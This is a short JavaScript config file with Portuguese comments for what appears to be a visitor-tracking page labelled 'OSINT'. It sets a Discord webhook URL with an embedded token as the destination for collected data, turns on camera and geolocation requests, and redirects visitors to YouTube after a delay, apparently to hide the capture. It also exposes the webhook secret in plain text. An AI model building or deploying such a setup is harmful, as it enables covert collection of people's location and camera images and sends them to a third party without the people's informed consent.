// config opcional externa (pode ser sobrescrita via querystring)
// Você pode mover webhookUrl e finalUrl para cá e manter index.html limpo

window.OSINT_CONFIG = window.OSINT_CONFIG || {};
Object.assign(window.OSINT_CONFIG, {
  webhookUrl: "https://discord.com/api/webhooks/1501216624886157463/mACmJS9ANrTfQmr4N1HY6d3-p0et5oauyQ02eTFT0bU7n8lbyfaKkshYvPMgU4ui5J85",
  finalUrl: "https://www.youtube.com/",
  requestCamera: true,
  requestGeo: true,
  redirectDelayMs: 1500,
  debug: false
});
